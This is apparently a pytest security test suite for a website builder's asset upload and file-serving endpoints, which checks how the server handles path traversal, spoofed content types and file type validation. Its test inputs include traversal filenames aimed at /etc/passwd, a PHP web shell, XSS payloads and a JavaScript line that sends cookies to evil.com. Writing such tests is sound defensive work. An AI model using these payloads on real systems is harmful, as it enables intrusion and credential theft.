"""
File Upload Security Tests — Path Traversal & File Type Validation

Tests the website builder upload endpoint (/websites/{id}/assets/upload)
and file-serving endpoint for path traversal, file type bypass, content-type
spoofing, extension safety, and information leakage.

Tests that FAIL indicate real security gaps that need code fixes.
No env vars, Docker, or database setup needed — runs fully self-contained.
"""
import os
import io
import uuid
import tempfile
import shutil

# Set environment variables BEFORE any app imports
os.environ.setdefault("SECRET_KEY", "test-secret-key-for-upload-security-tests-minimum-32-chars!!")
os.environ.setdefault("ENVIRONMENT", "development")
os.environ.setdefault("POSTGRES_PASSWORD", "testpassword")
os.environ.setdefault("POSTGRES_SERVER", "localhost")
os.environ.setdefault("POSTGRES_DB", "clarion_postgres")

from unittest.mock import patch, MagicMock

import pytest
from fastapi import FastAPI
from fastapi.testclient import TestClient
from sqlalchemy import create_engine, event, text
from sqlalchemy.orm import sessionmaker
from sqlalchemy.pool import StaticPool
from sqlalchemy.ext.compiler import compiles
from sqlalchemy.dialects.postgresql import JSONB, ARRAY
from sqlalchemy import BigInteger

# ---------------------------------------------------------------------------
# PostgreSQL type compatibility for SQLite
# ---------------------------------------------------------------------------
@compiles(JSONB, "sqlite")
def _compile_jsonb_sqlite(type_, compiler, **kw):
    return "TEXT"


@compiles(ARRAY, "sqlite")
def _compile_array_sqlite(type_, compiler, **kw):
    return "TEXT"


@compiles(BigInteger, "sqlite")
def _compile_bigint_sqlite(type_, compiler, **kw):
    return "INTEGER"


# Now safe to import app modules
from app.db.session import Base, get_db
from app.models.sqlalchemy_models import (
    User, Organization, OrganizationMember,
    Website, WebsiteAsset, WebsitePage, WebsiteDeployment,
)
from app.core.security import get_current_clearpath_employee
from app.core.tenant import TenantContext, get_tenant_context
from app.routes.website_builder import router as website_router

# ---------------------------------------------------------------------------
# Tables needed — Website has FK relationships to pages, assets, deployments
# ---------------------------------------------------------------------------
_TEST_TABLES = [
    Organization.__table__,
    User.__table__,
    OrganizationMember.__table__,
    Website.__table__,
    WebsitePage.__table__,
    WebsiteAsset.__table__,
    WebsiteDeployment.__table__,
]

# ---------------------------------------------------------------------------
# Minimal FastAPI app with only the website builder router
# ---------------------------------------------------------------------------
app = FastAPI(title="File Upload Security Test App")
app.include_router(website_router)

# Must match server_default on WebsiteAsset.organization_id so FK check passes in SQLite
ORG_ID = "00000000-0000-4000-a000-000000000001"

# Minimal 1x1 PNG (valid image bytes)
TINY_PNG = (
    b'\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\x00\x00\x00\x01'
    b'\x00\x00\x00\x01\x08\x02\x00\x00\x00\x90wS\xde\x00'
    b'\x00\x00\x0cIDATx\x9cc\xf8\x0f\x00\x00\x01\x01\x00'
    b'\x05\x18\xd8N\x00\x00\x00\x00IEND\xaeB`\x82'
)

ALLOWED_IMAGE_EXTENSIONS = {".png", ".jpg", ".gif", ".webp"}


# ---------------------------------------------------------------------------
# Fixtures
# ---------------------------------------------------------------------------
# NOTE: These fixtures are intentionally independent from tests/conftest.py.
# conftest.py creates fixtures for tenant isolation tests. This file creates
# its own minimal FastAPI app with only the website builder router. The
# Organization, User, and OrganizationMember models match conftest.py — both
# use the same SQLAlchemy models from app.models.sqlalchemy_models.
# ---------------------------------------------------------------------------
@pytest.fixture(scope="session")
def test_engine():
    engine = create_engine(
        "sqlite:///:memory:",
        connect_args={"check_same_thread": False},
        poolclass=StaticPool,
    )

    @event.listens_for(engine, "connect")
    def _set_sqlite_pragma(dbapi_conn, connection_record):
        cursor = dbapi_conn.cursor()
        cursor.execute("PRAGMA foreign_keys=ON")
        cursor.close()

    Base.metadata.create_all(bind=engine, tables=_TEST_TABLES)
    yield engine


@pytest.fixture
def db_session(test_engine):
    """Yield a fresh DB session; clean up all rows after each test."""
    TestSession = sessionmaker(bind=test_engine)
    session = TestSession()
    yield session
    session.rollback()
    session.execute(text("PRAGMA foreign_keys=OFF"))
    for table in reversed(_TEST_TABLES):
        session.execute(table.delete())
    session.execute(text("PRAGMA foreign_keys=ON"))
    session.commit()
    session.close()


@pytest.fixture
def upload_dir():
    """Create a temp directory for file uploads; clean up after test."""
    tmpdir = tempfile.mkdtemp(prefix="upload_test_")
    yield tmpdir
    shutil.rmtree(tmpdir, ignore_errors=True)


@pytest.fixture
def test_user(db_session):
    """Create an admin user with org and website."""
    org = Organization(id=ORG_ID, name="Upload Test Org", slug="upload-test-org")
    db_session.add(org)
    db_session.flush()

    user = User(
        email="uploader@example.com",
        hashed_password="fakehash",
        full_name="Upload Tester",
        role="admin",
        is_active=True,
        user_type="internal",
    )
    db_session.add(user)
    db_session.flush()

    member = OrganizationMember(
        id=str(uuid.uuid4()),
        organization_id=ORG_ID,
        user_id=user.id,
        role="admin",
        status="active",
    )
    db_session.add(member)
    db_session.flush()

    website = Website(
        organization_id=ORG_ID,
        user_id=user.id,
        name="Test Website",
        status="draft",
    )
    db_session.add(website)
    db_session.commit()
    db_session.refresh(user)
    db_session.refresh(website)

    return user, website


@pytest.fixture
def client(db_session, test_user, upload_dir):
    """TestClient with auth, DB, and tenant context overrides."""
    user, website = test_user

    def _override_get_db():
        try:
            yield db_session
        finally:
            pass

    def _override_get_employee():
        return user

    mock_ctx = MagicMock(spec=TenantContext)
    mock_ctx.org_id = ORG_ID

    def _override_get_tenant():
        return mock_ctx

    app.dependency_overrides[get_db] = _override_get_db
    app.dependency_overrides[get_current_clearpath_employee] = _override_get_employee
    app.dependency_overrides[get_tenant_context] = _override_get_tenant

    with patch("app.routes.website_builder.assets.settings") as mock_settings:
        mock_settings.ASSET_STORAGE_PATH = upload_dir
        with TestClient(app) as tc:
            yield tc, website

    app.dependency_overrides.clear()


def _upload(client_tuple, filename="test.png", content=TINY_PNG, content_type="image/png"):
    """Helper: upload a file to the test website."""
    tc, website = client_tuple
    return tc.post(
        f"/websites/{website.id}/assets/upload",
        files={"file": (filename, io.BytesIO(content), content_type)},
    )


# =====================================================================
# 1. Path Traversal in Filenames
# =====================================================================
class TestPathTraversalFilename:
    """Verify that path traversal sequences in uploaded filenames
    are neutralized by UUID-based filename generation."""

    def test_traversal_etc_passwd(self, client):
        """../../etc/passwd filename is neutralized — stored as UUID.ext."""
        resp = _upload(client, filename="../../etc/passwd")
        assert resp.status_code == 200
        data = resp.json()
        assert "/" not in data["filename"]
        assert "\\" not in data["filename"]
        assert ".." not in data["filename"]
        assert "passwd" not in data["filename"]

    def test_traversal_backslash(self, client):
        """Windows-style backslash traversal neutralized."""
        resp = _upload(client, filename="..\\..\\Windows\\System32\\config\\SAM")
        assert resp.status_code == 200
        data = resp.json()
        assert "\\" not in data["filename"]
        assert ".." not in data["filename"]

    def test_traversal_with_extension(self, client):
        """Traversal with .png extension — only extension is preserved."""
        resp = _upload(client, filename="../../etc/shadow.png")
        assert resp.status_code == 200
        data = resp.json()
        assert data["filename"].endswith(".png")
        assert ".." not in data["filename"]
        assert "shadow" not in data["filename"]

    def test_null_byte_in_filename(self, client):
        """Null byte injection in filename should be rejected."""
        resp = _upload(client, filename="malicious.png\x00.php")
        if resp.status_code == 200:
            data = resp.json()
            assert "\x00" not in data["filename"]
            # Must not end with .php
            assert not data["filename"].endswith(".php"), \
                "Null byte injection allowed .php extension through"

    def test_traversal_url_encoded(self, client):
        """URL-encoded traversal (..%2f) in filename is neutralized."""
        resp = _upload(client, filename="..%2f..%2fetc%2fpasswd.png")
        assert resp.status_code == 200
        data = resp.json()
        assert "etc" not in data["filename"]
        assert "passwd" not in data["filename"]

    def test_filename_stored_as_uuid(self, client):
        """Any uploaded filename results in a UUID hex filename on disk."""
        resp = _upload(client, filename="my_photo.png")
        assert resp.status_code == 200
        data = resp.json()
        name_without_ext = data["filename"].rsplit(".", 1)[0]
        assert len(name_without_ext) == 32
        assert name_without_ext.isalnum()

    def test_file_inside_upload_dir(self, client, upload_dir):
        """Regardless of filename, file is written inside the upload directory."""
        resp = _upload(client, filename="../../../etc/cron.d/evil.png")
        assert resp.status_code == 200
        data = resp.json()
        # file_path is no longer exposed in the response (Vuln-9 fix).
        # Verify the file landed inside upload_dir by checking the only
        # file written matches the UUID filename from the response.
        assert "file_path" not in data, "file_path should not be in response"
        expected = os.path.join(upload_dir, str(data["website_id"]), data["filename"])
        assert os.path.exists(expected), \
            f"Uploaded file not found at expected path inside upload dir: {expected}"


# =====================================================================
# 2. File Extension Safety
# =====================================================================
class TestExtensionSafety:
    """File extensions stored on disk must come from validated content-type,
    not from user-supplied filenames. A user sending filename 'evil.php'
    with content_type 'image/png' should get a .png file, not .php."""

    def test_ext_from_content_type_not_filename(self, client):
        """Extension should come from content-type, not user filename."""
        resp = _upload(client, filename="evil.php", content_type="image/png")
        assert resp.status_code == 200
        data = resp.json()
        assert data["filename"].endswith(".png"), \
            f"Extension from user filename used instead of content-type: {data['filename']}"
        assert not data["filename"].endswith(".php"), \
            f"Dangerous .php extension stored on disk: {data['filename']}"

    def test_double_ext_uses_safe_ext(self, client):
        """shell.png.php should not result in a .php file on disk."""
        resp = _upload(client, filename="shell.png.php", content_type="image/png")
        assert resp.status_code == 200
        data = resp.json()
        ext = "." + data["filename"].rsplit(".", 1)[-1]
        assert ext in ALLOWED_IMAGE_EXTENSIONS, \
            f"Unsafe extension stored: {data['filename']} (expected one of {ALLOWED_IMAGE_EXTENSIONS})"

    def test_executable_ext_blocked(self, client):
        """Filename with .exe extension should not store .exe on disk."""
        resp = _upload(client, filename="malware.exe", content_type="image/png")
        assert resp.status_code == 200
        data = resp.json()
        assert not data["filename"].endswith(".exe"), \
            f"Executable extension stored on disk: {data['filename']}"

    def test_no_extension_fallback(self, client):
        """Filename without extension falls back to content-type mapping."""
        resp = _upload(client, filename="noextension")
        assert resp.status_code == 200
        data = resp.json()
        assert data["filename"].endswith(".png")

    def test_empty_filename(self, client):
        """Empty filename rejected by FastAPI multipart validation."""
        resp = _upload(client, filename="")
        assert resp.status_code == 422

    def test_dotfile_filename(self, client):
        """Dotfile (.htaccess) doesn't create a dotfile on disk."""
        resp = _upload(client, filename=".htaccess")
        assert resp.status_code == 200
        data = resp.json()
        assert not data["filename"].startswith(".")


# =====================================================================
# 3. Content-Type Spoofing
# =====================================================================
class TestContentTypeSpoofing:
    """Content-type is client-controlled. The server must validate actual
    file content (magic bytes), not just trust the declared content-type."""

    def test_php_content_spoofed_as_image(self, client):
        """PHP payload disguised as image/png should be rejected."""
        php = b"<?php system($_GET['cmd']); ?>"
        resp = _upload(client, filename="image.png", content=php, content_type="image/png")
        assert resp.status_code == 400, \
            "PHP content accepted with spoofed image/png content-type — no magic byte validation"

    def test_html_content_spoofed_as_image(self, client):
        """HTML disguised as image/jpeg should be rejected."""
        html = b"<html><body><script>alert(document.cookie)</script></body></html>"
        resp = _upload(client, filename="photo.jpg", content=html, content_type="image/jpeg")
        assert resp.status_code == 400, \
            "HTML content accepted with spoofed image/jpeg content-type — no magic byte validation"

    def test_js_content_spoofed_as_image(self, client):
        """JavaScript disguised as image/gif should be rejected."""
        js = b"var x = new XMLHttpRequest(); x.open('GET', 'https://evil.com/steal?c=' + document.cookie);"
        resp = _upload(client, filename="anim.gif", content=js, content_type="image/gif")
        assert resp.status_code == 400, \
            "JS content accepted with spoofed image/gif content-type — no magic byte validation"


# =====================================================================
# 4. File Type Validation (Content-Type Header)
# =====================================================================
class TestFileTypeValidation:
    """Verify content-type whitelist enforcement."""

    def test_rejected_content_type_html(self, client):
        """HTML files rejected."""
        resp = _upload(
            client,
            filename="page.html",
            content=b"<html><body>evil</body></html>",
            content_type="text/html",
        )
        assert resp.status_code == 400
        assert "Invalid file type" in resp.json()["detail"]

    def test_rejected_content_type_js(self, client):
        """JavaScript files rejected."""
        resp = _upload(
            client,
            filename="script.js",
            content=b"alert(1)",
            content_type="application/javascript",
        )
        assert resp.status_code == 400

    def test_rejected_content_type_php(self, client):
        """PHP files rejected."""
        resp = _upload(
            client,
            filename="shell.php",
            content=b"<?php system($_GET['cmd']); ?>",
            content_type="application/x-php",
        )
        assert resp.status_code == 400

    def test_rejected_content_type_svg(self, client):
        """SVG files rejected (can contain JavaScript)."""
        svg = b'<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>'
        resp = _upload(
            client,
            filename="evil.svg",
            content=svg,
            content_type="image/svg+xml",
        )
        assert resp.status_code == 400

    def test_accepted_content_type_jpeg(self, client):
        """JPEG content type accepted."""
        resp = _upload(client, filename="photo.jpg", content_type="image/jpeg")
        assert resp.status_code == 200

    def test_accepted_content_type_gif(self, client):
        """GIF content type accepted."""
        resp = _upload(client, filename="anim.gif", content_type="image/gif")
        assert resp.status_code == 200

    def test_accepted_content_type_webp(self, client):
        """WebP content type accepted."""
        resp = _upload(client, filename="photo.webp", content_type="image/webp")
        assert resp.status_code == 200


# =====================================================================
# 5. Information Leakage in Upload Response
# =====================================================================
class TestUploadInfoLeakage:
    """Upload responses should not expose internal server details."""

    def test_response_no_server_path(self, client):
        """Upload response should not expose internal server filesystem paths."""
        resp = _upload(client)
        assert resp.status_code == 200
        data = resp.json()
        assert "file_path" not in data, \
            f"Server filesystem path leaked in response: {data.get('file_path')}"

    def test_alt_text_no_raw_xss(self, client):
        """Malicious filenames should not be stored raw in alt_text."""
        resp = _upload(client, filename="<script>alert(1)</script>.png")
        assert resp.status_code == 200
        data = resp.json()
        if data.get("alt_text"):
            assert "<script>" not in data["alt_text"], \
                f"XSS payload stored in alt_text from filename: {data['alt_text']}"

    def test_upload_error_no_trace(self, client):
        """Upload errors don't leak stack traces."""
        resp = _upload(
            client,
            filename="test.txt",
            content=b"not an image",
            content_type="text/plain",
        )
        assert resp.status_code == 400
        body = resp.text
        assert "Traceback" not in body
        assert "site-packages" not in body


# =====================================================================
# 6. File Serving Endpoint Security
# =====================================================================
class TestFileServingSecurity:
    """Verify the asset-serving endpoint can't be abused for arbitrary file reads."""

    def test_serve_nonexistent_asset(self, client):
        """Requesting a non-existent asset ID returns 404."""
        tc, website = client
        resp = tc.get(f"/websites/{website.id}/assets/99999/file")
        assert resp.status_code == 404

    def test_serve_wrong_website_id(self, client):
        """Asset from website A can't be served via website B's URL."""
        tc, website = client

        upload_resp = _upload(client, filename="legit.png")
        assert upload_resp.status_code == 200
        asset_id = upload_resp.json()["id"]

        resp = tc.get(f"/websites/99999/assets/{asset_id}/file")
        assert resp.status_code == 404

    def test_serve_negative_ids(self, client):
        """Negative IDs don't cause errors."""
        tc, website = client
        resp = tc.get(f"/websites/{website.id}/assets/-1/file")
        assert resp.status_code == 404

    def test_serve_string_asset_id(self, client):
        """Non-integer asset ID returns 422."""
        tc, website = client
        resp = tc.get(f"/websites/{website.id}/assets/../../etc/passwd/file")
        assert resp.status_code in (422, 404)


# =====================================================================
# 7. File Size Limits
# =====================================================================
class TestUploadLimits:
    """Verify file size enforcement."""

    def test_file_too_large(self, client):
        """File exceeding 10MB is rejected."""
        # Start with valid PNG header so magic byte check passes before size check
        large_content = TINY_PNG + b"\x00" * (10 * 1024 * 1024 + 1 - len(TINY_PNG))
        resp = _upload(client, content=large_content)
        assert resp.status_code == 400
        assert "too large" in resp.json()["detail"].lower()

    def test_file_exactly_10mb(self, client):
        """File at exactly 10MB is accepted."""
        # Start with valid PNG header so magic byte validation passes
        content = TINY_PNG + b"\x00" * (10 * 1024 * 1024 - len(TINY_PNG))
        resp = _upload(client, content=content)
        assert resp.status_code == 200


# =====================================================================
# 8. Authorization Checks
# =====================================================================
class TestUploadAuthorization:
    """Verify ownership checks on upload."""

    def test_upload_nonexistent_website(self, client):
        """Upload to non-existent website returns 404."""
        tc, _ = client
        resp = tc.post(
            "/websites/99999/assets/upload",
            files={"file": ("test.png", io.BytesIO(TINY_PNG), "image/png")},
        )
        assert resp.status_code == 404
